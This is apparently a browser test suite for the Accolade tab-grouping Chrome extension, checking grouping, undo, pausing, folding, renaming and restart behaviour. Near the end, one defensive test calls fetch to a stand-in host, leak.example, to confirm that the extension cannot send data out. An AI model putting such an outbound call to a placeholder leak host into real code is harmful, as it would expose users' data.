// The promises in docs/design.md, checked in a real Chromium.
import assert from 'node:assert/strict';
import { describe, test } from 'node:test';
import { pages, wait } from './browser.mjs';
import { checker } from './helpers.mjs';

describe('in a real browser', { concurrency: 8 }, () => {
  const check = checker(test);

  check('new tabs are sorted as they open', async (b) => {
    await b.open('github.com', 'ikea.com');
    await b.stays('github.com ikea.com');
    await b.open('gitlab.com');
    await b.becomes('Code(github.com gitlab.com) ikea.com');
    await b.open('npmjs.com', 'example.org/1', 'example.org/2');
    await b.becomes('Code(github.com gitlab.com npmjs.com) ikea.com Example(example.org/1 example.org/2)');
    assert.equal(await b.run(async () => (await chrome.tabGroups.query({ title: 'Code' }))[0].color), 'blue');
  });

  check('a tab that goes to another topic moves to it', async (b) => {
    const [a] = await b.open('github.com', 'gitlab.com', 'npmjs.com', 'youtube.com', 'twitch.tv');
    await b.becomes('Code(github.com gitlab.com npmjs.com) Video(youtube.com twitch.tv)');
    await b.go(a, 'www.google.com/search');
    await b.stays('Code(google.com/search gitlab.com npmjs.com) Video(youtube.com twitch.tv)');
    await b.go(a, 'vimeo.com');
    await b.becomes('Code(gitlab.com npmjs.com) Video(vimeo.com youtube.com twitch.tv)');
  });

  check('links opened from a group stay with it unless they belong elsewhere', async (b) => {
    const [a] = await b.open('github.com', 'gitlab.com', 'twitch.tv', 'vimeo.com');
    await b.becomes('Code(github.com gitlab.com) Video(twitch.tv vimeo.com)');
    await b.show(a);
    const page = b.context.pages().find((p) => p.url() === 'https://github.com/');
    await page.click('#blog', { modifiers: ['Control'] });
    await b.stays('Code(github.com* someones-blog.dev/post gitlab.com) Video(twitch.tv vimeo.com)');
    await page.click('#blank', { modifiers: ['Control'] });
    await b.becomes('Code(github.com* someones-blog.dev/post gitlab.com) Video(youtube.com/watch?v=1 twitch.tv vimeo.com)');
  });

  check('right after installing, tabs that were already open wait for the button', async (b) => {
    await b.ask({ do: 'auto', on: false });
    await b.open('github.com', 'gitlab.com', 'ikea.com');
    await b.stays('github.com gitlab.com ikea.com'); // or this worker could still group them, after the next line
    await b.run(() => chrome.storage.local.clear());
    await b.restartWorker({ update: true });
    await b.open('npmjs.com', 'etsy.com');
    await b.stays('github.com gitlab.com ikea.com npmjs.com etsy.com');
    assert.equal((await b.settings()).auto, true);
    assert.equal((await b.ask({ do: 'view' })).canGroup, 5);
    await b.ask({ do: 'group' });
    await b.becomes('Code-(github.com gitlab.com npmjs.com) Shopping-(ikea.com etsy.com)');
  });

  check('paused means nothing moves, and tabs opened meanwhile wait for the button', async (b) => {
    await b.ask({ do: 'auto', on: false });
    const [a] = await b.open('github.com', 'gitlab.com');
    await b.stays('github.com gitlab.com');
    await b.ask({ do: 'auto', on: true });
    await b.go(a, 'github.com/another-page');
    await b.stays('github.com/another-page gitlab.com');
    await b.open('npmjs.com', 'pypi.org');
    await b.becomes('github.com/another-page gitlab.com Code(npmjs.com pypi.org)');
    assert.equal((await b.ask({ do: 'view' })).canGroup, 2);
  });

  check('the button groups everything, and undo puts it all back', async (b) => {
    await b.ask({ do: 'auto', on: false });
    const ids = await b.open('mail.google.com', 'ikea.com', 'github.com', 'etsy.com', 'hal.science', 'gitlab.com', 'arxiv.org', 'reddit.com', 'ebay.com');
    await b.run(async (ids) => {
      await chrome.tabs.update(ids[0], { pinned: true });
      const g = await chrome.tabs.group({ tabIds: [ids[4]] });
      await chrome.tabGroups.update(g, { title: 'Mine', color: 'pink' });
      await chrome.tabs.update(ids[2], { active: true });
    }, ids);
    const before = '^mail.google.com ikea.com github.com* etsy.com Mine(hal.science) gitlab.com arxiv.org reddit.com ebay.com';
    await b.becomes(before);
    const view = await b.ask({ do: 'view' });
    assert.deepEqual([view.auto, view.canGroup, view.undo, view.groups.length, view.pinned.length], [false, 5, 0, 1, 1]);
    assert.equal(view.total, view.pinned.length + view.loose.length + view.groups[0].tabs.length);
    await b.ask({ do: 'group' });
    await b.becomes('^mail.google.com Shopping-(ikea.com etsy.com ebay.com) Code(github.com* gitlab.com) Mine(hal.science) arxiv.org reddit.com');
    const done = await b.ask({ do: 'view' });
    assert.deepEqual([done.undo, done.canGroup], [5, 0]);
    await b.ask({ do: 'auto', on: true });
    await b.ask({ do: 'undo' });
    await b.stays(before);
    const undone = await b.ask({ do: 'view' });
    assert.deepEqual([undone.undo, undone.canGroup], [0, 5]);
  });

  check('undo copes with tabs that were opened and closed since', async (b) => {
    await b.ask({ do: 'auto', on: false });
    const ids = await b.open('ikea.com', 'github.com', 'etsy.com', 'gitlab.com', 'ebay.com', 'reddit.com');
    await b.run(async ([, , etsy, gitlab]) => {
      await chrome.tabGroups.update(await chrome.tabs.group({ tabIds: [etsy, gitlab] }), { title: 'Shopping', color: 'yellow' });
    }, ids);
    await b.becomes('ikea.com github.com Shopping(etsy.com gitlab.com) ebay.com reddit.com');
    await b.ask({ do: 'group' });
    await b.becomes('Shopping-(ikea.com etsy.com gitlab.com ebay.com) github.com reddit.com');
    await b.run(([, , etsy]) => chrome.tabs.remove(etsy), ids);
    await b.open('npmjs.com');
    await b.ask({ do: 'undo' });
    await b.stays('ikea.com github.com Shopping(gitlab.com) ebay.com reddit.com npmjs.com');
  });

  check('undo leaves alone what the user renamed or opened since', async (b) => {
    const ids = await b.open('example.org/1', 'github.com', 'gitlab.com');
    await b.becomes('example.org/1 Code(github.com gitlab.com)');
    const trip = await b.run(async (id) => {
      const trip = await chrome.tabs.group({ tabIds: id });
      await chrome.tabGroups.update(trip, { title: 'Trip', color: 'red', collapsed: true });
      return trip;
    }, ids[0]);
    await b.ask({ do: 'auto', on: false });
    await b.open('youtube.com', 'vimeo.com');
    await b.ask({ do: 'group' });
    await b.becomes('Trip-(example.org/1) Code-(github.com gitlab.com) Video-(youtube.com vimeo.com)');
    await b.run((id) => chrome.tabGroups.update(id, { title: 'Rome', color: 'green', collapsed: false }).then(() => {}), trip);
    await b.ask({ do: 'undo' });
    await b.stays('Rome(example.org/1) Code(github.com gitlab.com) youtube.com vimeo.com');
    assert.equal(await b.run(async (id) => (await chrome.tabGroups.get(id)).color, trip), 'green');
  });

  check('undo does not reach into another window, or bring back a deleted topic', async (b) => {
    const [x, y, ...rest] = await b.open('example.org', 'other.dev', 'arxiv.org', 'jstor.org', 'github.com');
    const mine = await b.make([x, y], 'Mine');
    await b.stays('Mine(example.org other.dev) Study(arxiv.org jstor.org) github.com');
    await b.ask({ do: 'auto', on: false });
    await b.open('gitlab.com');
    await b.run((id) => chrome.tabGroups.update(id, { collapsed: true }).then(() => {}), mine);
    await b.ask({ do: 'group' });
    await b.becomes('Mine-(example.org other.dev) Study-(arxiv.org jstor.org) Code-(github.com gitlab.com)');
    const other = await b.run(async (mine) => {
      const { id } = await chrome.windows.create({ url: 'https://recipes.net', focused: false });
      await chrome.tabGroups.move(mine, { windowId: id, index: -1 });
      await chrome.tabGroups.update(mine, { collapsed: false });
      return id;
    }, mine);
    await b.becomes('recipes.net* Mine(example.org other.dev)', other);
    await b.edit((s) => { s.topics = s.topics.filter((t) => t.id !== 'study'); });
    await b.run((ids) => chrome.tabs.ungroup(ids), rest.slice(0, 2));
    await b.ask({ do: 'undo' });
    await b.stays('Study(arxiv.org jstor.org) github.com gitlab.com');
    await b.stays('recipes.net* Mine(example.org other.dev)', other);
    await b.ask({ do: 'auto', on: true });
    await b.open('hal.science');
    await b.stays('Study(arxiv.org jstor.org) github.com gitlab.com hal.science');
  });

  check('a tab moved by hand is left alone until it goes to another site', async (b) => {
    const [a] = await b.open('github.com', 'gitlab.com', 'npmjs.com');
    await b.becomes('Code(github.com gitlab.com npmjs.com)');
    await wait(800);
    await b.run((id) => chrome.tabs.ungroup(id), a);
    await b.open('pypi.org');
    await b.stays('github.com Code(gitlab.com npmjs.com pypi.org)');
    await b.go(a, 'crates.io');
    await b.becomes('Code(crates.io gitlab.com npmjs.com pypi.org)');
  });

  check('once such a tab has been elsewhere, it is a tab like any other', async (b) => {
    const [a] = await b.open('github.com/1', 'gitlab.com', 'npmjs.com', 'youtube.com', 'twitch.tv');
    await b.becomes('Code(github.com/1 gitlab.com npmjs.com) Video(youtube.com twitch.tv)');
    await wait(800);
    await b.run((id) => chrome.tabs.ungroup(id), a);
    await b.stays('github.com/1 Code(gitlab.com npmjs.com) Video(youtube.com twitch.tv)');
    await b.go(a, 'www.google.com/search');
    await b.go(a, 'github.com/2');
    await b.stays('github.com/2 Code(gitlab.com npmjs.com) Video(youtube.com twitch.tv)');
    await b.go(a, 'vimeo.com');
    await b.becomes('Code(gitlab.com npmjs.com) Video(vimeo.com youtube.com twitch.tv)');
    await b.go(a, 'github.com/3');
    await b.becomes('Code(gitlab.com npmjs.com github.com/3) Video(youtube.com twitch.tv)');
    await b.ask({ do: 'auto', on: false });
    const [c] = await b.open('pypi.org/old');
    await wait(1000);
    await b.ask({ do: 'auto', on: true });
    await b.stays('Code(gitlab.com npmjs.com github.com/3) Video(youtube.com twitch.tv) pypi.org/old');
    await b.go(c, 'youtube.com/x');
    await b.becomes('Code(gitlab.com npmjs.com github.com/3) Video(youtube.com twitch.tv youtube.com/x)');
    await b.go(c, 'pypi.org/new');
    await b.becomes('Code(gitlab.com npmjs.com github.com/3 pypi.org/new) Video(youtube.com twitch.tv)');
  });

  check('the button makes a tab that was moved by hand like any other', async (b) => {
    const [a] = await b.open('github.com', 'gitlab.com', 'npmjs.com', 'arxiv.org', 'jstor.org');
    await b.becomes('Code(github.com gitlab.com npmjs.com) Study(arxiv.org jstor.org)');
    await wait(800);
    await b.run((id) => chrome.tabs.ungroup(id), a);
    await b.stays('github.com Code(gitlab.com npmjs.com) Study(arxiv.org jstor.org)');
    await b.ask({ do: 'group' });
    await b.becomes('Code-(github.com gitlab.com npmjs.com) Study-(arxiv.org jstor.org)');
    await b.edit((s) => {
      for (const t of s.topics) t.sites = t.sites.filter((site) => site !== 'github.com');
      s.topics.find((t) => t.id === 'study').sites.push('github.com');
    });
    await b.becomes('Code-(gitlab.com npmjs.com) Study(github.com arxiv.org jstor.org)');
  });

  check('a tab taken out of its group while it loads stays out', async (b) => {
    pages.set('slow.github.com/', { title: 'slow', wait: 3000 });
    await b.open('github.com', 'gitlab.com');
    await b.becomes('Code(github.com gitlab.com)');
    const slow = await b.run(async () => {
      const { id } = await chrome.tabs.create({ url: 'https://slow.github.com/', active: false });
      await chrome.tabs.group({ groupId: (await chrome.tabGroups.query({}))[0].id, tabIds: id }); // as a link opened from the group
      return id;
    });
    await wait(1200);
    await b.run((id) => chrome.tabs.ungroup(id), slow);
    await wait(2500);
    await b.stays('Code(github.com gitlab.com) slow.github.com');
  });

  check('what is reopened comes back the way it was', async (b) => {
    const [a, , , y] = await b.open('github.com', 'gitlab.com', 'npmjs.com', 'youtube.com', 'vimeo.com', 'twitch.tv');
    await b.becomes('Code(github.com gitlab.com npmjs.com) Video(youtube.com vimeo.com twitch.tv)');
    await wait(800);
    await b.run(async ([a, y]) => {
      await chrome.tabs.ungroup(a);
      await chrome.tabs.group({ groupId: (await chrome.tabGroups.query({ title: 'Code' }))[0].id, tabIds: y });
    }, [a, y]);
    const strip = 'github.com Code(gitlab.com npmjs.com youtube.com) Video(vimeo.com twitch.tv)';
    await b.stays(strip);
    for (const [id, site] of [[a, 'github.com'], [y, 'youtube.com']]) {
      await b.run((id) => chrome.tabs.remove(id), id);
      await wait(300);
      await b.reopen();
      await b.stays(strip.replace(site, `${site}*`));
    }
    await b.run(async () => { // a copy of a tab is a new tab
      const [{ id }] = await chrome.tabs.query({ url: 'https://github.com/' });
      await chrome.tabs.duplicate(id);
    });
    await b.becomes('github.com Code(github.com* gitlab.com npmjs.com youtube.com) Video(vimeo.com twitch.tv)');
  }, { reopen: true });

  check('a window that is reopened comes back the way it was, and carries on', async (b) => {
    const newest = () => b.run(async () => (await chrome.windows.getAll()).at(-1).id);
    const w = await b.run(async (urls) => (await chrome.windows.create({ url: urls.map((x) => `https://${x}`) })).id,
      ['github.com', 'gitlab.com', 'npmjs.com', 'youtube.com', 'vimeo.com', 'example.org/1', 'example.org/2', 'example.org/3', 'ikea.com', 'etsy.com']);
    await b.becomes('Code(github.com* gitlab.com npmjs.com) Video(youtube.com vimeo.com) Example(example.org/1 example.org/2 example.org/3) Shopping(ikea.com etsy.com)', w);
    await wait(800);
    await b.run(async (windowId) => {
      const id = async (site) => (await chrome.tabs.query({ windowId, url: `https://${site}/*` }))[0].id;
      await chrome.tabs.ungroup([await id('github.com'), await id('ikea.com'), await id('etsy.com')]);
      await chrome.tabs.group({ groupId: (await chrome.tabGroups.query({ windowId, title: 'Code' }))[0].id, tabIds: await id('youtube.com') });
    }, w);
    const strip = 'github.com* Code(gitlab.com npmjs.com youtube.com) Video(vimeo.com) Example(example.org/1 example.org/2 example.org/3) ikea.com etsy.com';
    await b.stays(strip, w);
    await b.run((w) => chrome.windows.remove(w), w);
    await wait(500);
    await b.reopen();
    await wait(300);
    const again = await newest();
    await b.stays(strip, again);
    await b.run((windowId) => chrome.tabs.create({ windowId, url: 'https://example.org/4', active: false }).then(() => {}), again);
    await b.becomes(strip.replace('example.org/3', 'example.org/3 example.org/4'), again);
  }, { reopen: true });

  check('a page that keeps changing its address does not hold up the others', async (b) => {
    await b.open('vimeo.com');
    await wait(300);
    await b.context.pages().find((p) => p.url() === 'https://vimeo.com/').evaluate(() => {
      let n = 0;
      setInterval(() => history.replaceState(null, '', `/?t=${n += 1}`), 300);
    });
    await b.open('github.com', 'gitlab.com');
    let now;
    for (let i = 0; i < 50 && !now?.includes('Code('); i++) { now = await b.strip(); await wait(100); }
    assert.match(now, / Code\(github\.com gitlab\.com\)$/);
  });

  check('a tab moved by hand is still left alone after it was put to sleep', async (b) => {
    const [a] = await b.open('github.com', 'gitlab.com', 'npmjs.com');
    await b.becomes('Code(github.com gitlab.com npmjs.com)');
    await wait(800);
    await b.run((id) => chrome.tabs.ungroup(id), a);
    await wait(1200);
    await b.run((id) => chrome.tabs.discard(id).then(() => {}), a);
    await b.open('pypi.org');
    await b.stays('github.com Code(gitlab.com npmjs.com pypi.org)');
  });

  check("the user's own group is left alone, one named like a topic is used", async (b) => {
    await b.ask({ do: 'auto', on: false });
    const [a, c] = await b.open('github.com', 'youtube.com', 'ikea.com');
    await b.make([a], 'Thesis');
    await b.make([c], 'shopping');
    await b.ask({ do: 'auto', on: true });
    await b.open('gitlab.com', 'etsy.com');
    await b.stays('Thesis(github.com) shopping(youtube.com etsy.com) ikea.com gitlab.com');
  });

  check("a group the user named after a site in it stays the user's own", async (b) => {
    const ids = await b.open('example.org/1', 'other.dev', 'recipes.net');
    await b.make(ids, 'Example');
    await b.stays('Example(example.org/1 other.dev recipes.net)');
    await b.go(ids[0], 'third.dev');
    await b.open('example.org/2');
    await b.stays('Example(third.dev other.dev recipes.net) example.org/2');
  });

  check('a group that gets the name of another topic becomes the group of that topic', async (b) => {
    await b.open('github.com', 'gitlab.com', 'example.org/1', 'example.org/2');
    await b.becomes('Code(github.com gitlab.com) Example(example.org/1 example.org/2)');
    await wait(800);
    await b.run(async () => {
      await chrome.tabGroups.update((await chrome.tabGroups.query({ title: 'Code' }))[0].id, { title: 'Work' });
      await chrome.tabGroups.update((await chrome.tabGroups.query({ title: 'Example' }))[0].id, { title: 'Study' });
    });
    await b.stays('Work(github.com gitlab.com) Study(example.org/1 example.org/2)');
    await b.open('trello.com', 'arxiv.org', 'npmjs.com', 'pypi.org');
    await b.stays('Work(github.com gitlab.com trello.com) Study(example.org/1 example.org/2 arxiv.org) Code(npmjs.com pypi.org)');
  });

  check('naming a new group with a pause in between does not rename a topic', async (b) => {
    const trip = await b.make(await b.open('example.org'), 'Travel');
    await wait(2200);
    await b.type(trip, ' Japan');
    await wait(2200);
    assert.deepEqual((await b.settings()).topics.map((t) => t.name).filter((name) => name.startsWith('Travel')), ['Travel']);
    await b.open('booking.com/1', 'booking.com/2');
    await b.stays('Travel Japan(example.org) Travel(booking.com/1 booking.com/2)');
  });

  check('a name is not cut short while it is typed', async (b) => {
    await b.open('github.com', 'gitlab.com');
    await b.becomes('Code(github.com gitlab.com)');
    await wait(1600);
    // The rest of the name comes at the very moment when the first letters have been saved.
    await b.run(async () => {
      const [{ id }] = await chrome.tabGroups.query({});
      for (const name of ['Dev', 'Des', 'Def']) {
        await new Promise((done) => {
          const saved = () => {
            chrome.storage.onChanged.removeListener(saved);
            chrome.tabGroups.update(id, { title: `${name}elopment` });
            setTimeout(done, 2500);
          };
          chrome.storage.onChanged.addListener(saved);
          chrome.tabGroups.update(id, { title: name });
        });
        if ((await chrome.tabGroups.get(id)).title !== `${name}elopment`) throw new Error(`cut short to ${(await chrome.tabGroups.get(id)).title}`);
      }
    });
    await b.becomes('Defelopment(github.com gitlab.com)');
    assert.equal((await b.settings()).topics[0].name, 'Defelopment');
  });

  check('a name or colour given in the tab strip sticks, in every window', async (b) => {
    await b.open('github.com', 'gitlab.com', 'example.org/1', 'example.org/2');
    await b.becomes('Code(github.com gitlab.com) Example(example.org/1 example.org/2)');
    const other = await b.run(async () => (await chrome.windows.create({ url: ['https://npmjs.com', 'https://pypi.org'], focused: false })).id);
    await b.becomes('Code(npmjs.com* pypi.org)', other);
    await wait(800);
    await b.run(async (other) => {
      const [code] = (await chrome.tabGroups.query({ title: 'Code' })).filter((g) => g.windowId !== other);
      for (const title of ['S', 'Stud', 'Study', 'Dev']) await chrome.tabGroups.update(code.id, { title, color: 'purple' });
      const [example] = await chrome.tabGroups.query({ title: 'Example' });
      await chrome.tabGroups.update(example.id, { title: 'Club' });
    }, other);
    await b.becomes('Dev(npmjs.com* pypi.org)', other);
    const { topics, looks } = await b.settings();
    const code = topics.find((x) => x.id === 'code');
    assert.deepEqual([code.name, code.color, looks['example.org']], ['Dev', 'purple', { name: 'Club' }]);
    assert.ok(topics.some((x) => x.name === 'Study'));
    await b.stays('Dev(github.com gitlab.com) Club(example.org/1 example.org/2)');
  });

  check('a group nobody uses folds, and the time starts when it is left', async (b) => {
    const [code, , video] = await b.open('github.com', 'gitlab.com', 'youtube.com', 'twitch.tv', 'ikea.com', 'etsy.com');
    await b.becomes('Code(github.com gitlab.com) Video(youtube.com twitch.tv) Shopping(ikea.com etsy.com)');
    await b.show(video);
    await b.later(14);
    await b.stays('Code(github.com gitlab.com) Video(youtube.com* twitch.tv) Shopping(ikea.com etsy.com)');
    await b.later(16);
    await b.becomes('Code-(github.com gitlab.com) Video(youtube.com* twitch.tv) Shopping-(ikea.com etsy.com)');
    await b.later(40);
    await b.show(code);
    await b.becomes('Code(github.com* gitlab.com) Video(youtube.com twitch.tv) Shopping-(ikea.com etsy.com)');
    await b.later(54);
    await b.stays('Code(github.com* gitlab.com) Video(youtube.com twitch.tv) Shopping-(ikea.com etsy.com)');
    await b.later(56);
    await b.becomes('Code(github.com* gitlab.com) Video-(youtube.com twitch.tv) Shopping-(ikea.com etsy.com)');
  });

  check('a folded group opens for a new tab, and stays open when the user opens it', async (b) => {
    await b.open('github.com', 'gitlab.com');
    await b.becomes('Code(github.com gitlab.com)');
    await b.later(16);
    await b.becomes('Code-(github.com gitlab.com)');
    await b.open('npmjs.com');
    await b.stays('Code(github.com gitlab.com npmjs.com)');
    await b.later(40);
    await b.becomes('Code-(github.com gitlab.com npmjs.com)');
    await b.run(async () => { await chrome.tabGroups.update((await chrome.tabGroups.query({}))[0].id, { collapsed: false }); });
    await b.stays('Code(github.com gitlab.com npmjs.com)');
  });

  check('folding can be turned off, and does not happen while paused', async (b) => {
    await b.open('github.com', 'gitlab.com');
    await b.becomes('Code(github.com gitlab.com)');
    await b.edit((s) => { s.foldAfter = 0; });
    await b.later(100);
    await b.stays('Code(github.com gitlab.com)');
    await b.edit((s) => { s.foldAfter = 15; s.auto = false; });
    await b.later(200);
    await b.stays('Code(github.com gitlab.com)');
    await b.edit((s) => { s.auto = true; });
    await b.becomes('Code-(github.com gitlab.com)');
  });

  check('after quitting and reopening the browser it carries on', async (b) => {
    const [a] = await b.open('github.com', 'gitlab.com', 'npmjs.com', 'ikea.com', 'example.org/1', 'example.org/2');
    await b.becomes('Code(github.com gitlab.com npmjs.com) ikea.com Example(example.org/1 example.org/2)');
    await wait(800);
    await b.run((id) => chrome.tabs.ungroup(id), a);
    await b.becomes('github.com Code(gitlab.com npmjs.com) ikea.com Example(example.org/1 example.org/2)');
    await wait(1500);
    await b.restart();
    await b.stays('github.com Code(gitlab.com npmjs.com) ikea.com Example(example.org/1 example.org/2)');
    await b.open('pypi.org', 'etsy.com', 'example.org/3');
    await b.stays('github.com Code(gitlab.com npmjs.com pypi.org) Shopping(ikea.com etsy.com) Example(example.org/1 example.org/2 example.org/3)');
  });

  check('after an update of the extension it carries on', async (b) => {
    await b.open('github.com', 'gitlab.com', 'example.org/1', 'example.org/2');
    await b.becomes('Code(github.com gitlab.com) Example(example.org/1 example.org/2)');
    await b.restartWorker({ update: true });
    await b.open('npmjs.com', 'example.org/3');
    await b.stays('Code(github.com gitlab.com npmjs.com) Example(example.org/1 example.org/2 example.org/3)');
  });

  check('it remembers everything when Chrome stops its worker', async (b) => {
    await b.ask({ do: 'auto', on: false });
    await b.open('github.com', 'ikea.com', 'gitlab.com');
    await b.becomes('github.com ikea.com gitlab.com');
    await b.ask({ do: 'group' });
    await b.becomes('Code-(github.com gitlab.com) ikea.com');
    await b.restartWorker();
    assert.equal((await b.ask({ do: 'view' })).undo, 2);
    await b.ask({ do: 'undo' });
    await b.stays('github.com ikea.com gitlab.com');
  });

  check('a group that Chrome did not let it name is named later', async (b) => {
    await b.run(() => { chrome.tabGroups.update = () => new Promise(() => {}); }); // it is stopped in the middle
    await b.open('github.com', 'gitlab.com');
    await b.becomes('(github.com gitlab.com)');
    await b.restartWorker();
    await b.open('npmjs.com');
    await b.becomes('Code(github.com gitlab.com npmjs.com)');
  });

  check('sorting survives a tab being dragged and a tab that closes in between', async (b) => {
    await b.run(() => {
      const real = chrome.tabs.group.bind(chrome.tabs);
      let calls = 0;
      chrome.tabs.group = async (options) => {
        calls += 1;
        if (calls <= 2) throw new Error('Tabs cannot be edited right now (user may be dragging a tab).');
        if (calls === 3) await chrome.tabs.remove(options.tabIds[0]);
        return real(options);
      };
    });
    await b.open('github.com', 'gitlab.com', 'npmjs.com');
    await b.becomes('Code(gitlab.com npmjs.com)');
  });

  check('each window has its own groups, and a group can move to another window', async (b) => {
    await b.open('github.com', 'gitlab.com', 'youtube.com', 'twitch.tv');
    await b.becomes('Code(github.com gitlab.com) Video(youtube.com twitch.tv)');
    const other = await b.run(async () => (await chrome.windows.create({ url: ['https://npmjs.com', 'https://pypi.org'], focused: false })).id);
    await b.becomes('Code(npmjs.com* pypi.org)', other);
    await b.run(async (windowId) => { await chrome.tabGroups.move((await chrome.tabGroups.query({ title: 'Video' }))[0].id, { windowId, index: -1 }); }, other);
    await b.run(async (windowId) => { await chrome.tabs.create({ windowId, url: 'https://vimeo.com', active: false }); }, other);
    await b.stays('Code(npmjs.com* pypi.org) Video(youtube.com twitch.tv vimeo.com)', other);
    await b.stays('Code(github.com gitlab.com)');
  });

  check('changes to the topics reach the tabs that are open', async (b) => {
    await b.open('example.org/1', 'example.org/2', 'khanacademy.org', 'github.com', 'gitlab.com');
    await b.becomes('Example(example.org/1 example.org/2) khanacademy.org Code(github.com gitlab.com)');
    const study = (s) => s.topics.find((t) => t.id === 'study');
    await b.edit((s) => { study(s).sites.push('example.org'); });
    await b.becomes('Study(example.org/1 example.org/2 khanacademy.org) Code(github.com gitlab.com)');
    await b.edit((s) => { study(s).name = 'School'; study(s).color = 'pink'; });
    await b.becomes('School(example.org/1 example.org/2 khanacademy.org) Code(github.com gitlab.com)');
    await b.edit((s) => { s.never = ['github.com']; });
    await b.stays('School(example.org/1 example.org/2 khanacademy.org) github.com Code(gitlab.com)');
  });

  check('a deleted topic leaves its group to the user, and gets it back when it returns', async (b) => {
    const [, , blog] = await b.open('arxiv.org', 'jstor.org', 'someones-blog.dev');
    await b.becomes('Study(arxiv.org jstor.org) someones-blog.dev');
    await wait(800);
    await b.run(async (id) => { await chrome.tabs.group({ groupId: (await chrome.tabGroups.query({}))[0].id, tabIds: id }); }, blog);
    await b.stays('Study(arxiv.org jstor.org someones-blog.dev)');
    const { topics } = await b.settings();
    await b.edit((s) => { s.topics = s.topics.filter((t) => t.id !== 'study'); });
    await b.stays('Study(arxiv.org jstor.org someones-blog.dev)');
    await b.open('hal.science');
    await b.stays('Study(arxiv.org jstor.org someones-blog.dev) hal.science');
    await b.edit((s) => { s.topics = topics; });
    await b.becomes('Study(arxiv.org jstor.org someones-blog.dev hal.science)');
    await wait(1600);
    await b.run(async () => { await chrome.tabGroups.update((await chrome.tabGroups.query({}))[0].id, { title: 'School' }); });
    await wait(2200);
    assert.equal((await b.settings()).topics.find((t) => t.id === 'study').name, 'School', 'and it is a group of Accolade again');
  });

  check('a group that is shared with other people gets no tabs and keeps its name', async (b) => {
    await b.open('github.com', 'gitlab.com');
    await b.becomes('Code(github.com gitlab.com)');
    // Sharing a group takes an account, so Chrome's answer is changed instead.
    await b.run(async () => {
      const real = chrome.tabGroups.query;
      const [{ id }] = await real({});
      chrome.tabGroups.query = async (what) => (await real(what)).map((g) => ({ ...g, shared: g.id === id }));
    });
    await b.edit((s) => { s.topics.find((t) => t.id === 'code').name = 'Dev'; });
    await b.stays('Code(github.com gitlab.com)');
    await b.open('npmjs.com', 'pypi.org');
    await b.stays('Code(github.com gitlab.com) Dev(npmjs.com pypi.org)');
  });

  check('a group whose topic was deleted while paused belongs to the user', async (b) => {
    await b.open('github.com', 'gitlab.com');
    await b.becomes('Code(github.com gitlab.com)');
    await b.ask({ do: 'auto', on: false });
    await b.edit((s) => { s.topics = s.topics.filter((t) => t.id !== 'code'); });
    await b.stays('Code(github.com gitlab.com)');
    await b.run(async () => { const [{ id }] = await chrome.tabGroups.query({}); await chrome.tabGroups.update(id, { title: 'Mine' }); });
    assert.deepEqual((await b.ask({ do: 'view' })).groups?.map((g) => g.name), ['Mine']);
  });

  check('turned off and on again it is as before', async (b) => {
    const [, moved] = await b.open('github.com/1', 'github.com/2', 'github.com/3');
    await b.becomes('Code(github.com/1 github.com/2 github.com/3)');
    await b.run((id) => chrome.tabs.ungroup(id), moved);
    await b.becomes('Code(github.com/1 github.com/3) github.com/2');
    await b.ask({ do: 'auto', on: false });
    await b.turnOffAndOn();
    assert.equal(await b.run(() => chrome.action.getTitle({})), 'Accolade (paused)');
    await b.ask({ do: 'auto', on: true });
    await b.open('github.com/4');
    await b.stays('Code(github.com/1 github.com/3 github.com/4) github.com/2');
  });

  check('nothing can be sent to a website', async (b) => {
    const send = (where) => fetch(`https://leak.example/${where}`, { mode: 'no-cors' }).then(() => 'sent', () => 'refused');
    const page = await b.context.newPage();
    await page.goto(`chrome-extension://${b.id}/settings/settings.html`);
    assert.deepEqual([await b.run(send, 'worker'), await page.evaluate(send, 'page')], ['refused', 'refused']);
    assert.deepEqual(b.asked.filter((x) => x.startsWith('leak.example')), []);
  });

  check('the toolbar icon says when it is paused, also after a restart', async (b) => {
    const says = async (expected) => {
      let title;
      for (let i = 0; i < 40 && title !== expected; i++) { title = await b.run(() => chrome.action.getTitle({})); await wait(50); }
      assert.equal(title, expected);
    };
    await says('Accolade');
    await b.ask({ do: 'auto', on: false });
    await says('Accolade (paused)');
    assert.equal((await b.settings()).auto, false);
    await b.restart();
    await says('Accolade (paused)');
  });
});
